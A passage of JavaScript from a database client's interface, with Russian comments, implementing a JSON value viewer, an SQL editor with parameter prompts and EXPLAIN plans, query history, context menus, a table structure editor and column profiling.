  // render the v-tree into a body element (gutter line-numbers + fold arrows, hover highlight)
  function jvRender(body, root) {
    const all = []; jvFlatten(root, null, 0, true, all);
    body.innerHTML = '';
    const CAP = 4000;   // guard against a huge jsonb cell freezing the UI with тысячи DOM-строк
    const lines = all.length > CAP ? all.slice(0, CAP) : all;
    lines.forEach((ln, i) => {
      const row = el('div', 'jv-line' + (ln.foldable ? ' foldable' : ''));
      const gut = el('div', 'jv-gutter');
      gut.appendChild(el('span', 'jv-ln', String(i + 1)));
      const fold = el('span', 'jv-fold');
      if (ln.foldable) { const ch = icon(ln.collapsed ? 'chevron-right' : 'chevron-down', 11); ch.classList.add('jv-chev'); fold.appendChild(ch); }
      gut.appendChild(fold);
      const content = el('div', 'jv-content'); content.style.paddingLeft = (ln.depth * 16 + 4) + 'px';
      for (const p of ln.parts) content.appendChild(el('span', p.cls, p.text));
      row.append(gut, content);
      if (ln.foldable) row.onclick = () => { if (ln.node.collapsed) ln.node.collapsed = false; else jvSetDeep(ln.node, true); jvRender(body, root); };
      body.appendChild(row);
    });
    if (all.length > CAP) body.appendChild(el('div', 'jv-cap', `… показано ${CAP} из ${all.length} строк — сверните узлы или копируйте JSON целиком`));
  }
  function showCellValue(v, colName) {
    let panel = document.getElementById('db-valpanel');
    const fresh = !panel;
    if (fresh) { panel = el('div', 'db-valpanel'); panel.id = 'db-valpanel'; document.body.appendChild(panel); }
    panel.innerHTML = '';
    const det = detectValue(v);
    const head = el('div', 'db-valpanel-head');
    const colEl = el('span', 'db-valpanel-col', colName || 'значение'); colEl.dataset.noI18n = '';
    head.append(colEl);
    head.appendChild(el('span', 'db-valpanel-badge', { 'null': 'NULL', json: 'JSON', xml: 'XML', number: 'число', bool: 'bool', text: 'текст' }[det.kind] || 'текст'));
    head.appendChild((() => { const s = el('span'); s.style.flex = '1'; return s; })());
    const body = el('div', 'db-valpanel-body');
    body.dataset.noI18n = '';
    const info = el('div', 'db-valpanel-info');
    if (det.kind === 'json' && det.data && typeof det.data === 'object') {
      const root = jvBuild(det.data);
      const foldAll = iconBtn('drow-act', 'fold', 'Свернуть всё', 13); foldAll.onclick = () => { jvSetDeep(root, true); jvRender(body, root); };
      const unfoldAll = iconBtn('drow-act', 'unfold', 'Развернуть всё', 13); unfoldAll.onclick = () => { jvSetDeep(root, false); jvRender(body, root); };
      const firstLvl = iconBtn('drow-act', 'list-ordered', 'Развернуть первый уровень', 13); firstLvl.onclick = () => { jvSetDeep(root, true); root.collapsed = false; jvRender(body, root); };
      const copyJson = iconBtn('drow-act', 'braces', 'Копировать весь JSON', 13); copyJson.onclick = () => { lite.copyText(JSON.stringify(det.data, null, 2)); toast('JSON скопирован'); };
      const infoBtn = iconBtn('drow-act', 'info', 'Информация о JSON', 13);
      const applyInfo = () => { const on = !!dbUi.jsonInfo; info.classList.toggle('on', on); infoBtn.classList.toggle('on', on); };
      infoBtn.onclick = () => { dbUi.jsonInfo = !dbUi.jsonInfo; saveDbUi(); applyInfo(); };
      head.append(foldAll, unfoldAll, firstLvl, copyJson, infoBtn);
      // info bar content
      const m = jvMetrics(det.data);
      const chip = (k, val) => { const c = el('span', 'jv-chip'); c.append(el('span', 'jv-chip-k', k), el('span', 'jv-chip-v', String(val))); return c; };
      info.append(
        chip('тип', m.rootType), chip('верхний уровень', m.topLevel), chip('всего ключей', m.totalKeys),
        chip('глубина', m.maxDepth), chip('объектов', m.objects), chip('массивов', m.arrays),
        chip('значений', m.values), chip('символов', m.chars), chip('объём', jvFmtBytes(m.bytes)),
      );
      body.classList.add('jv');
      panel.append(head, info, body);
      applyInfo();
      jvRender(body, root);
    } else {
      const copy = iconBtn('drow-act', 'copy', 'Копировать значение', 13);
      copy.onclick = () => { lite.copyText(v == null ? '' : (isBinary(v) ? fmtVal(v) : typeof v === 'object' ? JSON.stringify(v, null, 2) : String(v))); toast('Скопировано'); };
      head.append(copy);
      if (det.kind === 'null') { const p = el('pre', 'db-valpanel-pre db-null'); p.textContent = 'NULL'; body.appendChild(p); }
      else { const p = el('pre', 'db-valpanel-pre'); p.textContent = det.text; if (det.kind === 'number') p.classList.add('jv-num'); body.appendChild(p); }
      panel.append(head, body);
    }
    const close = iconBtn('drow-act', 'x', 'Закрыть', 13); close.onclick = () => { panel.classList.remove('on'); setTimeout(() => panel.remove(), 180); };
    head.append(close);
    if (fresh) requestAnimationFrame(() => panel.classList.add('on')); else panel.classList.add('on');
  }

  // ============================================================ SQL tab
  function dbDialect() { return dbActiveConn.type === 'mysql' ? MySQL : dbActiveConn.type === 'sqlite' ? SQLite : PostgreSQL; }
  function buildSchemaObj() {
    const out = {}; if (!dbColsCache) return out;
    for (const [k, cols] of Object.entries(dbColsCache)) { out[k] = cols; const bare = k.includes('.') ? k.split('.').slice(-1)[0] : k; if (!out[bare]) out[bare] = cols; }
    return out;
  }
  function renderSqlTab(body, t) {
    const edWrap = el('div', 'db-sql-editor'); body.appendChild(edWrap);
    const bar = el('div', 'db-sql-bar');
    const run = el('button', 'btn primary db-run', '▶ Выполнить'); run.title = 'Ctrl+Enter (выделение/запрос под курсором)'; run.onclick = () => runSql(t);
    const fmt = el('button', 'btn', 'Формат'); fmt.title = 'Форматировать SQL'; fmt.onclick = () => { if (t.editor) { const out = formatSql(t.editor.state.doc.toString()); t.editor.dispatch({ changes: { from: 0, to: t.editor.state.doc.length, insert: out } }); } };
    const explain = el('button', 'btn', 'EXPLAIN'); explain.onclick = () => explainQuery(t);
    const save = el('button', 'btn', '★ Сохранить'); save.title = 'Сохранить запрос под именем'; save.onclick = () => saveNamedQuery(t);
    const hist = el('button', 'btn', 'История'); hist.onclick = (e) => historyMenu(e, t);
    const imp = el('button', 'btn', '⬇ Импорт'); imp.title = 'Загрузить SQL-файл'; imp.onclick = async () => { const r = await lite.db.openText(); if (r && r.ok && t.editor) t.editor.dispatch({ changes: { from: 0, to: t.editor.state.doc.length, insert: r.content } }); else if (r && r.error) toast(r.error, { kind: 'err' }); };
    const cancel = el('button', 'btn db-cancel', '■ Отмена'); cancel.style.display = 'none'; cancel.onclick = () => lite.db.cancel(dbActiveId);
    bar.append(run, fmt, explain, save, hist, imp, cancel);
    const expBtn = el('button', 'btn db-exp-open', 'Экспорт…'); expBtn.title = 'Экспорт / копирование результата'; expBtn.style.marginLeft = 'auto';
    expBtn.onclick = () => { if (t.lastResult && t.lastResult.columns) openExportModal(t.lastResult, 'query'); else toast('Нет результата'); };
    bar.appendChild(expBtn);
    body.appendChild(bar);
    const res = el('div', 'db-sql-result'); body.appendChild(res); t.resultEl = res; t.cancelBtn = cancel;

    if (t.editor) { try { t.editor.destroy(); } catch (_) {} }
    const schemaObj = buildSchemaObj();
    const state = EditorState.create({
      doc: t.sql || '',
      extensions: [
        lineNumbers(), history(), drawSelection(), indentOnInput(), bracketMatching(),
        autocompletion(), syntaxHighlighting(defaultHighlightStyle),
        sql({ dialect: dbDialect(), schema: schemaObj }), oneDark, liteEditorTheme,
        keymap.of([
          { key: 'Ctrl-Enter', run: () => { runSql(t); return true; } },
          { key: 'Mod-Enter', run: () => { runSql(t); return true; } },
          { key: 'Tab', run: acceptCompletion }, indentWithTab, ...completionKeymap, ...defaultKeymap, ...historyKeymap,
        ]),
        EditorView.updateListener.of((u) => { if (u.docChanged) t.sql = u.state.doc.toString(); }),
      ],
    });
    t.editor = new EditorView({ state, parent: edWrap });
    if (t.lastResult) showSqlResult(t, t.lastResult);
  }
  function currentSqlText(t) {
    const ed = t.editor; if (!ed) return '';
    const sel = ed.state.selection.main;
    if (!sel.empty) return ed.state.sliceDoc(sel.from, sel.to).trim();
    // Оператор под курсором: «;» ищем только в коде (не в строках, комментариях и $$-телах функций).
    // Курсор после «;» в конце строки или на пустой строке — берём ближайший оператор выше, а не весь текст.
    const doc = ed.state.doc.toString(); const pos = sel.head;
    const ranges = splitSqlStatements(doc);
    const textOf = (r) => doc.slice(r.from, r.to).trim();
    const empty = (r) => !stripSqlLiterals(doc.slice(r.from, r.to)).trim();
    let k = ranges.findIndex((r) => pos >= r.from && pos <= r.to);
    if (k < 0) k = ranges.length - 1;
    while (k > 0 && empty(ranges[k])) k--;
    return empty(ranges[k]) ? doc.trim() : textOf(ranges[k]);
  }
  async function runSql(t) {
    if (!t.editor) return;
    const text = currentSqlText(t); if (!text) return;
    runWithParams(text, (finalText) => {
      if (dbActiveConn && dbActiveConn.isProd && isDestructiveSql(finalText)) { prodGuard(finalText, () => execSql(t, finalText)); return; }
      execSql(t, finalText);
    });
  }
  // Подстановка :name перед запуском. Параметры ищутся только в коде (lib/sqlro.js): «'10:30'» или «'a:b'»
  // в строке раньше тоже считались параметрами и подменялись значением прямо внутри литерала.
  function runWithParams(text, cont, onCancel) {
    const names = findSqlParams(text);
    if (!names.length) { cont(text); return; }
    let settled = false;   // отмену тоже сообщаем — вызывающий может ждать ответа промисом
    const finish = (v) => { if (settled) return; settled = true; if (v == null) { if (onCancel) onCancel(); } else cont(v); };
    const { m, close } = makeModal('<h2>Параметры запроса</h2><div class="db-form" id="dbparams"></div>', () => finish(null));
    m.classList.add('db-modal');
    const host = m.querySelector('#dbparams'); const ins = {};
    for (const n of names) { const w = el('div', 'db-field'); w.append(el('label', null, ':' + n)); const i = el('input'); ins[n] = i; w.append(i); host.appendChild(w); }
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '10px';
    const ok = el('button', 'btn primary', 'Выполнить'); ok.onclick = () => { const out = substituteSqlParams(text, (n) => (ins[n] ? litParam(ins[n].value === '' ? null : ins[n].value) : ':' + n)); finish(out); close(); };
    const cancel = el('button', 'btn', 'Отмена'); cancel.onclick = () => { finish(null); close(); };
    acts.append(ok, cancel); host.appendChild(acts);
    setTimeout(() => ins[names[0]].focus(), 30);
  }
  async function execSql(t, text) {
    // Пока запрос вкладки выполняется, второй не запускаем: двойной Ctrl+Enter выполнял INSERT/UPDATE
    // дважды (подключение исполняет их по очереди — оба доходили до базы). Сначала «Отмена» или ожидание.
    if (t._running) { toast('Запрос ещё выполняется — дождитесь его или нажмите «Отмена»', { kind: 'warn' }); return; }
    pushHistory(text);
    const res = t.resultEl; if (!res) return;
    res.innerHTML = '<div class="git-loading">Выполняю…</div>';
    t.lastResult = null;
    if (t.cancelBtn && dbActiveConn.type !== 'sqlite') t.cancelBtn.style.display = '';
    const seq = ++execSeq; t._seq = seq; const t0 = performance.now();
    t._running = true;
    let r;
    try { r = await lite.db.query(dbActiveId, text); }
    finally { t._running = false; }
    if (t._seq !== seq) return;
    if (t.cancelBtn) t.cancelBtn.style.display = 'none';
    const ms = Math.round(performance.now() - t0);
    res.innerHTML = '';
    if (r.error) { res.appendChild(el('div', 'docker-err', r.error)); return; }
    r._ms = ms; t.lastResult = r; showSqlResult(t, r);
    // a DDL/DML run may have changed the schema → drop caches (обычный SELECT схему не меняет)
    if (isDestructiveSql(text)) { dbSchema = null; metaCache.clear(); dbRelationsCache = null; }
  }
  // ---- graphical EXPLAIN
  async function explainQuery(t) {
    if (!t.editor) return; let text = currentSqlText(t); if (!text) return; text = text.replace(/;\s*$/, '');
    // Выделено несколько операторов: EXPLAIN встал бы только перед первым, а остальные (UPDATE/DELETE…)
    // выполнились бы по-настоящему — без подтверждения PRODUCTION, от кнопки, которая «ничего не выполняет».
    if (sqlStatementCount(text, dbActiveConn.type) > 1) { toast('EXPLAIN строится для одного запроса — выделите один оператор', { kind: 'err' }); return; }
    const res = t.resultEl; if (!res) return; res.innerHTML = '<div class="git-loading">EXPLAIN…</div>';
    t.lastResult = null; const type = dbActiveConn.type;
    const q = type === 'postgres' ? `EXPLAIN (FORMAT JSON) ${text}` : type === 'mysql' ? `EXPLAIN FORMAT=JSON ${text}` : `EXPLAIN QUERY PLAN ${text}`;
    const r = await lite.db.query(dbActiveId, q);
    res.innerHTML = '';
    if (r.error) { res.appendChild(el('div', 'docker-err', r.error)); return; }
    res.appendChild(el('div', 'db-result-info', 'План выполнения'));
    const host = el('div', 'db-plan'); res.appendChild(host);
    try {
      if (type === 'postgres') renderPgPlan(host, r);
      else if (type === 'mysql') renderJsonPlan(host, r);
      else renderSqlitePlan(host, r);
    } catch (e) { host.appendChild(el('div', 'docker-err', 'Не удалось разобрать план: ' + (e.message || e))); const pre = el('pre', 'db-ddl-pre'); pre.textContent = JSON.stringify(r.rows, null, 2); host.appendChild(pre); }
  }
  function renderPgPlan(host, r) {
    let plan = r.rows[0][0]; if (typeof plan === 'string') plan = JSON.parse(plan);
    const root = plan[0].Plan; const maxCost = root['Total Cost'] || 1;
    const node = (n) => {
      const div = el('div', 'db-plan-node');
      const head = el('div', 'db-plan-head');
      const share = (n['Total Cost'] || 0) / maxCost;
      if (share > 0.5) head.classList.add('hot');
      head.append(el('span', 'db-plan-type', n['Node Type'] + (n['Relation Name'] ? ' · ' + n['Relation Name'] : '') + (n['Index Name'] ? ' (' + n['Index Name'] + ')' : '')));
      const bits = [`cost ${n['Total Cost']}`, `rows ${n['Plan Rows']}`]; if (n['Actual Total Time'] != null) bits.push(`${n['Actual Total Time']} мс`); if (n['Filter']) bits.push('filter');
      head.append(el('span', 'db-plan-cost', bits.join(' · ')));
      div.appendChild(head);
      if (n['Node Type'] === 'Seq Scan' && (n['Plan Rows'] || 0) > 1000) div.appendChild(el('div', 'db-plan-hint', '⚠ Seq Scan по большой таблице — возможно, поможет индекс' + (n['Filter'] ? ' на колонке из ' + n['Filter'] : '')));
      if (n.Plans) { const kids = el('div', 'db-plan-kids'); n.Plans.forEach((k) => kids.appendChild(node(k))); div.appendChild(kids); }
      return div;
    };
    host.appendChild(node(root));
  }
  function renderJsonPlan(host, r) {
    let plan = r.rows[0][0]; if (typeof plan === 'string') plan = JSON.parse(plan);
    const pre = el('pre', 'db-ddl-pre'); pre.textContent = JSON.stringify(plan, null, 2); host.appendChild(pre);
  }
  function renderSqlitePlan(host, r) {
    // rows: id, parent, notused, detail → indent by parent chain
    const byId = new Map(); r.rows.forEach((row) => byId.set(row[0], { id: row[0], parent: row[1], detail: row[3], kids: [] }));
    const roots = []; for (const n of byId.values()) { const p = byId.get(n.parent); if (p) p.kids.push(n); else roots.push(n); }
    const node = (n) => { const div = el('div', 'db-plan-node'); div.appendChild(el('div', 'db-plan-head', n.detail)); if (n.kids.length) { const k = el('div', 'db-plan-kids'); n.kids.forEach((c) => k.appendChild(node(c))); div.appendChild(k); } return div; };
    roots.forEach((n) => host.appendChild(node(n)));
  }
  function showSqlResult(t, r) {
    const res = t.resultEl; if (!res) return; res.innerHTML = '';
    if (r.columns && r.columns.length) {
      const info = el('div', 'db-result-info'); info.append(el('span', null, `${r.rows.length} строк${r._ms != null ? ` · ${r._ms} мс` : ''}`));
      const chartBtn = el('button', 'db-exp-btn', '📊 График'); chartBtn.onclick = () => openChart(r.columns, r.colTypes, r.rows); info.appendChild(chartBtn);
      res.appendChild(info);
      let sortState = null; const rows = r.rows.slice();
      const selFoot = el('div', 'db-selfoot');
      const rerender = () => { res.querySelector('.db-grid')?.remove(); const g = makeGrid({ columns: r.columns, colTypes: r.colTypes, rows, sortState, onSelStats: (st) => { selFoot.textContent = fmtStats(st); selFoot.classList.toggle('on', !!st); }, onSort: (col) => { const ci = r.columns.indexOf(col); if (sortState && sortState.col === col) sortState.dir = sortState.dir === 'asc' ? 'desc' : 'asc'; else sortState = { col, dir: 'asc' }; const numeric = r.colTypes && r.colTypes[ci] === 'number'; rows.sort((a, b) => { let x = a[ci], y = b[ci]; if (x == null) return 1; if (y == null) return -1; if (numeric) { x = Number(x); y = Number(y); } return (x > y ? 1 : x < y ? -1 : 0) * (sortState.dir === 'asc' ? 1 : -1); }); rerender(); }, onCellMenu: (e, val, colName, _rv, _ri, selInfo) => cellMenu(e, val, colName, null, null, r.columns, null, null, r, selInfo) }); res.insertBefore(g.element, selFoot); };
      res.appendChild(selFoot); rerender();
    } else {
      res.appendChild(el('div', 'db-result-info', `Готово${r.rowCount != null ? ` · затронуто строк: ${r.rowCount}` : ''}${r._ms != null ? ` · ${r._ms} мс` : ''}`));
    }
  }

  // ---- query history + named saved queries (persisted in dbUi)
  function pushHistory(sql) { dbUi.history = dbUi.history || []; if (dbUi.history[0] === sql) return; dbUi.history.unshift(sql); if (dbUi.history.length > 50) dbUi.history.length = 50; saveDbUi(); }
  function loadInto(t, s) { if (t.editor) t.editor.dispatch({ changes: { from: 0, to: t.editor.state.doc.length, insert: s } }); }
  // общий путь «сохранить SQL в избранные»: из консоли (по кнопке вкладки) и из карточки AI-ответа
  function saveQueryAs(sql) {
    const text = String(sql || '').trim(); if (!text) { toast('Пустой запрос'); return; }
    showPrompt('Сохранить запрос', 'Имя запроса', '', (name) => {
      dbUi.saved = dbUi.saved || []; const i = dbUi.saved.findIndex((x) => x.name === name);
      if (i >= 0) dbUi.saved[i].sql = text; else dbUi.saved.unshift({ name, sql: text });
      saveDbUi(); toast('Сохранено: ' + name);
    });
  }
  function saveNamedQuery(t) { saveQueryAs((t.editor && t.editor.state.doc.toString()) || ''); }
  const SNIPPETS = [
    ['Список таблиц', "SELECT table_schema, table_name FROM information_schema.tables WHERE table_schema NOT IN ('pg_catalog','information_schema','mysql','performance_schema','sys') ORDER BY 1,2;"],
    ['Размеры таблиц (Postgres)', 'SELECT relname AS table, pg_size_pretty(pg_total_relation_size(relid)) AS size FROM pg_stat_user_tables ORDER BY pg_total_relation_size(relid) DESC;'],
    ['Активные запросы (Postgres)', "SELECT pid, state, query FROM pg_stat_activity WHERE state <> 'idle' ORDER BY query_start;"],
    ['Шаблон с параметром', 'SELECT * FROM /*таблица*/ WHERE id = :id;'],
  ];
  function historyMenu(e, t) {
    const items = [];
    const saved = dbUi.saved || [];
    if (saved.length) { for (const s of saved) items.push({ label: '★ ' + s.name, action: () => loadInto(t, s.sql) }); items.push({ sep: true }); }
    for (const [name, sql] of SNIPPETS) items.push({ label: '◇ ' + name, action: () => loadInto(t, sql) });
    items.push({ sep: true });
    for (const s of (dbUi.history || []).slice(0, 15)) items.push({ label: s.replace(/\s+/g, ' ').slice(0, 70), action: () => loadInto(t, s) });
    showMenu(e.clientX, e.clientY, items);
  }
  // ---- object palette (Ctrl+P): fuzzy jump to table/column
  function openPalette() {
    if (!dbActiveId || !dbSchema) return;
    const items = [];
    for (const sch of dbSchema.schemas) for (const tb of sch.tables) items.push({ label: (sch.name ? sch.name + '.' : '') + tb.name, schema: sch.name, table: tb.name, view: tb.view });
    if (dbColsCache) for (const [k, cols] of Object.entries(dbColsCache)) { const dot = k.indexOf('.'); const schema = dot >= 0 ? k.slice(0, dot) : null; const table = dot >= 0 ? k.slice(dot + 1) : k; for (const col of cols) items.push({ label: k + '.' + col, schema, table, col }); }
    const { m, close } = makeModal('<h2>Переход к объекту</h2><input id="dbpal" class="db-tree-search" placeholder="таблица или колонка…"><div id="dbpallist" class="db-pal-list"></div>'); m.classList.add('db-modal');
    const inp = m.querySelector('#dbpal'); inp.style.width = '100%'; const list = m.querySelector('#dbpallist');
    let active = 0, filtered = [];
    const pick = (it) => { close(); openTableTab(it.schema, it.table, !!it.view); };
    const paint = () => { [...list.children].forEach((c, i) => c.classList.toggle('on', i === active)); list.children[active] && list.children[active].scrollIntoView({ block: 'nearest' }); };
    const render = () => { const q = inp.value.trim().toLowerCase(); filtered = (q ? items.filter((i) => i.label.toLowerCase().includes(q)) : items).slice(0, 300); active = 0; list.innerHTML = ''; filtered.forEach((it, i) => { const r = el('div', 'db-pal-item' + (i === 0 ? ' on' : '')); r.textContent = it.label; r.onclick = () => pick(it); list.appendChild(r); }); };
    inp.oninput = render;
    inp.onkeydown = (e) => { if (e.key === 'ArrowDown') { e.preventDefault(); active = Math.min(filtered.length - 1, active + 1); paint(); } else if (e.key === 'ArrowUp') { e.preventDefault(); active = Math.max(0, active - 1); paint(); } else if (e.key === 'Enter') { e.preventDefault(); if (filtered[active]) pick(filtered[active]); } };
    render(); setTimeout(() => inp.focus(), 30);
  }

  // ============================================================ context menus
  function showMenu(x, y, items) {
    document.querySelector('.db-ctxmenu')?.remove();
    const menu = el('div', 'db-ctxmenu'); menu.style.left = x + 'px'; menu.style.top = y + 'px';
    for (const it of items) { if (it.sep) { menu.appendChild(el('div', 'db-ctx-sep')); continue; } const mi = el('div', 'db-ctx-item' + (it.danger ? ' danger' : '')); mi.textContent = it.label; mi.onclick = () => { menu.remove(); it.action(); }; menu.appendChild(mi); }
    document.body.appendChild(menu);
    const close = (ev) => { if (!menu.contains(ev.target)) { menu.remove(); document.removeEventListener('mousedown', close); } };
    setTimeout(() => document.addEventListener('mousedown', close), 0);
    const r = menu.getBoundingClientRect(); if (r.right > innerWidth) menu.style.left = (innerWidth - r.width - 6) + 'px'; if (r.bottom > innerHeight) menu.style.top = (innerHeight - r.height - 6) + 'px';
  }
  function tableMenu(e, schema, table) {
    const qn = qual(schema, table);
    showMenu(e.clientX, e.clientY, [
      { label: 'Открыть данные', action: () => openTableTab(schema, table, false) },
      { label: 'SELECT 100 строк', action: () => autorun(`SELECT * FROM ${qn} LIMIT 100;`) },
      { label: 'COUNT(*)', action: () => autorun(`SELECT COUNT(*) FROM ${qn};`) },
      { label: 'Структура', action: () => { openTableTab(schema, table, false); const t = findTab(tabKeyTable(schema, table)); if (t) { t.mode = 'structure'; renderTabBody($('#db-tabbody')); } } },
      { label: 'DDL', action: () => openDdlTab(schema, table) },
      { label: 'Изменить структуру…', action: () => tableEditor(schema, table) },
      { sep: true },
      { label: 'Копировать имя', action: () => { lite.copyText(table); toast('Скопировано'); } },
      { label: 'INSERT-шаблон', action: () => insertTemplate(schema, table) },
      { sep: true },
      { label: 'DROP TABLE…', danger: true, action: () => showConfirm('Удалить таблицу?', `${qn} будет удалена безвозвратно.`, 'DROP', () => autorun(`DROP TABLE ${qn};`)) },
    ]);
  }
  function cellMenu(e, val, colName, rowValues, t, columns, ri, meta, resultObj, selInfo) {
    const items = [
      { label: 'Копировать значение', action: () => { lite.copyText(val == null ? '' : (typeof val === 'object' ? JSON.stringify(val) : String(val))); toast('Скопировано'); } },
      { label: 'Показать значение', action: () => showCellValue(val, colName) },
      { label: 'Копировать имя колонки', action: () => { lite.copyText(colName); toast('Скопировано'); } },
    ];
    // выделено несколько ячеек (Ctrl/Shift-клики или драг) → копируем именно их, а не ячейку под курсором
    if (selInfo && selInfo.size > 1) {
      items.splice(1, 0, { label: `Копировать выбранные (${selInfo.size})`, action: () => { lite.copyText(selInfo.text()); toast(`Скопировано ячеек: ${selInfo.size}`); } });
    }
    if (t && columns) {
      items.push({ sep: true });
      items.push({ label: `Фильтр: ${colName} = …`, action: () => guardPending(t, () => { t.where = `${qIdent(colName)} = ${lit(val)}`; t.page = 0; renderTabBody($('#db-tabbody')); }) });
      const col = meta && meta.columns && meta.columns.find((c) => c.name === colName);
      if (col && col.fk && val != null) {
        items.push({ label: `→ Перейти: ${col.fk.table}.${col.fk.column}`, action: () => openTableFiltered(col.fk.schema || t.schema, col.fk.table, `${qIdent(col.fk.column)} = ${lit(val)}`) });
      }
      if (col && val != null) {
        items.push({ label: 'Показать ссылающиеся →', action: async () => { await showUsages(t, colName, val); } });
      }
    }
    const res = resultObj || (t && t.lastResult);
    if (res && res.columns && res.rows) {
      const ci = res.columns.indexOf(colName); const name = (t && t.table) || 'query';
      items.push({ sep: true });
      if (ci >= 0) items.push({ label: `Копировать колонку как IN (…)`, action: () => copyInList(colName, ci, res.rows) });
      items.push({ label: 'Копировать как Markdown', action: () => copyResultAs('markdown', res.columns, res.rows) });
      items.push({ label: 'Копировать как CSV', action: () => copyResultAs('csv', res.columns, res.rows) });
      items.push({ label: 'Копировать как JSON', action: () => copyResultAs('json', res.columns, res.rows) });
      items.push({ label: 'Копировать как INSERT', action: () => copyResultAs('insert', res.columns, res.rows, name) });
    }
    showMenu(e.clientX, e.clientY, items);
  }
  // ---- visual table editor (generates ALTER, runs in a transaction)
  async function tableEditor(schema, table) {
    const meta = await getMeta(schema, table); if (meta.error) { toast(meta.error, { kind: 'err' }); return; }
    const tq = qual(schema, table); const stmts = [];
    // имя таблицы приходит из базы — текстом, а не разметкой (makeModal вставляет innerHTML)
    const { m, close } = makeModal('<h2></h2><div class="db-ed"></div>'); m.classList.add('db-modal');
    m.querySelector('h2').textContent = `Изменить структуру: ${table}`;
    const host = m.querySelector('.db-ed');
    const inp = (ph) => { const i = el('input'); i.placeholder = ph; return i; };
    const out = el('pre', 'db-ddl-pre'); out.dataset.noI18n = ''; const refresh = () => { out.textContent = stmts.join('\n') || '— нет изменений —'; };
    // add column
    const acName = inp('имя'); const acType = inp('тип (varchar(50), int, …)'); const acNull = el('input'); acNull.type = 'checkbox'; acNull.checked = true; const acDef = inp('DEFAULT (опц.)');
    const addColBtn = el('button', 'btn', '+ колонку'); addColBtn.onclick = () => { if (!acName.value.trim() || !acType.value.trim()) { toast('Имя и тип'); return; } stmts.push(`ALTER TABLE ${tq} ADD COLUMN ${qIdent(acName.value.trim())} ${acType.value.trim()}${acNull.checked ? '' : ' NOT NULL'}${acDef.value.trim() ? ' DEFAULT ' + acDef.value.trim() : ''};`); refresh(); };
    const acRow = el('div', 'db-ed-row'); acRow.append(acName, acType, labelChk('NULL', acNull), acDef, addColBtn);
    host.append(el('div', 'db-ed-h', 'Добавить колонку'), acRow);
    // drop column
    const dcSel = el('select'); for (const c of meta.columns) dcSel.appendChild(new Option(c.name, c.name));
    const dropColBtn = el('button', 'btn', '− колонку'); dropColBtn.onclick = () => { stmts.push(`ALTER TABLE ${tq} DROP COLUMN ${qIdent(dcSel.value)};`); refresh(); };
    const dcRow = el('div', 'db-ed-row'); dcRow.append(dcSel, dropColBtn);
    host.append(el('div', 'db-ed-h', 'Удалить колонку'), dcRow);
    // add index
    const ixName = inp('имя индекса'); const ixCols = inp('колонки через запятую'); const ixUniq = el('input'); ixUniq.type = 'checkbox';
    const addIxBtn = el('button', 'btn', '+ индекс'); addIxBtn.onclick = () => { if (!ixName.value.trim() || !ixCols.value.trim()) { toast('Имя и колонки'); return; } const cols = ixCols.value.split(',').map((s) => qIdent(s.trim())).join(', '); stmts.push(`CREATE ${ixUniq.checked ? 'UNIQUE ' : ''}INDEX ${qIdent(ixName.value.trim())} ON ${tq} (${cols});`); refresh(); };
    const ixRow = el('div', 'db-ed-row'); ixRow.append(ixName, ixCols, labelChk('UNIQUE', ixUniq), addIxBtn);
    host.append(el('div', 'db-ed-h', 'Добавить индекс'), ixRow);
    // output + actions
    host.append(el('div', 'db-ed-h', 'SQL'), out); refresh();
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '10px';
    const undo = el('button', 'btn', 'Убрать последнее'); undo.onclick = () => { stmts.pop(); refresh(); };
    const exec = el('button', 'btn primary', 'Выполнить'); exec.onclick = () => { if (!stmts.length) return; prodGuard(stmts.join(' '), async () => { const r = await lite.db.transaction(dbActiveId, stmts); if (r && r.ok) { toast('Применено'); close(); metaCache.delete((schema ? schema + '.' : '') + table); dbSchema = null; invalidateTableCaches(); if (dbOpen) renderDbPanel(); } else toast((r && r.error) || 'Ошибка', { kind: 'err' }); }); };
    acts.append(undo, exec); host.appendChild(acts);
  }
  function labelChk(text, node) { const w = el('label', 'db-check'); w.append(node, document.createTextNode(' ' + text)); return w; }
  function headerMenu(e, colName, t, meta) {
    showMenu(e.clientX, e.clientY, [
      { label: 'Сортировать ↑', action: () => guardPending(t, () => { t.orderBy = colName; t.orderDir = 'asc'; t.page = 0; renderTabBody($('#db-tabbody')); }) },
      { label: 'Сортировать ↓', action: () => guardPending(t, () => { t.orderBy = colName; t.orderDir = 'desc'; t.page = 0; renderTabBody($('#db-tabbody')); }) },
      { sep: true },
      { label: 'Профайлинг колонки', action: () => profileColumn(t, colName, meta) },
      { label: 'Копировать имя колонки', action: () => { lite.copyText(colName); toast('Скопировано'); } },
    ]);
  }
  async function profileColumn(t, colName, meta) {
    const connId = dbActiveId;
    const conn = dbActiveConn;
    const col = meta && meta.columns && meta.columns.find((c) => c.name === colName);
    const numeric = col && /\b(int|integer|numeric|real|double|decimal|float|money|serial|bigint|smallint)\b/i.test(col.type || '');
    const c = qIdent(colName); const tbl = qual(t.schema, t.table);
    const rawWhere = t.where && String(t.where).trim();
    // имя колонки приходит из базы — текстом, а не разметкой (makeModal вставляет innerHTML)
    const { m } = makeModal('<h2></h2><div id="dbprof" class="db-prof"><div class="git-loading">Считаю…</div></div>'); m.classList.add('db-modal');
    const titleH2 = m.querySelector('h2');
    titleH2.textContent = `Профайл колонки: ${colName}`;
    titleH2.dataset.noI18n = '';
    const host = m.querySelector('#dbprof');
    if (rawWhere && (sqlStatementCount(rawWhere, conn && conn.type) > 1 || !isReadOnlySql(rawWhere, conn && conn.type))) {
      host.innerHTML = ''; host.appendChild(el('div', 'docker-err', 'Недопустимый фильтр WHERE: разрешено только одно читающее условие.'));
      return;
    }
    const wh = rawWhere ? ` WHERE (${rawWhere}\n)` : '';
    const roOpts = { timeoutMs: conn && conn.isProd ? 15000 : 30000 };
    const agg = await lite.db.queryRo(connId, `SELECT COUNT(*) AS total, COUNT(${c}) AS nonnull, COUNT(DISTINCT ${c}) AS distinctc, MIN(${c}) AS mn, MAX(${c}) AS mx${numeric ? `, AVG(${c}) AS avgv` : ''} FROM ${tbl}${wh}`, roOpts);
    if (agg.error) { host.innerHTML = ''; host.appendChild(el('div', 'docker-err', agg.error)); return; }
    const [total, nonnull, distinctc, mn, mx, avgv] = agg.rows[0].map((x) => x);
    const tot = Number(total) || 0; const nullc = tot - (Number(nonnull) || 0);
    host.innerHTML = '';
    const stats = [
      ['Всего строк', tot], ['Заполнено', nonnull], ['NULL', `${nullc} (${tot ? (nullc / tot * 100).toFixed(1) : 0}%)`],
      ['Уникальных', distinctc], ['Минимум', mn], ['Максимум', mx],
    ];
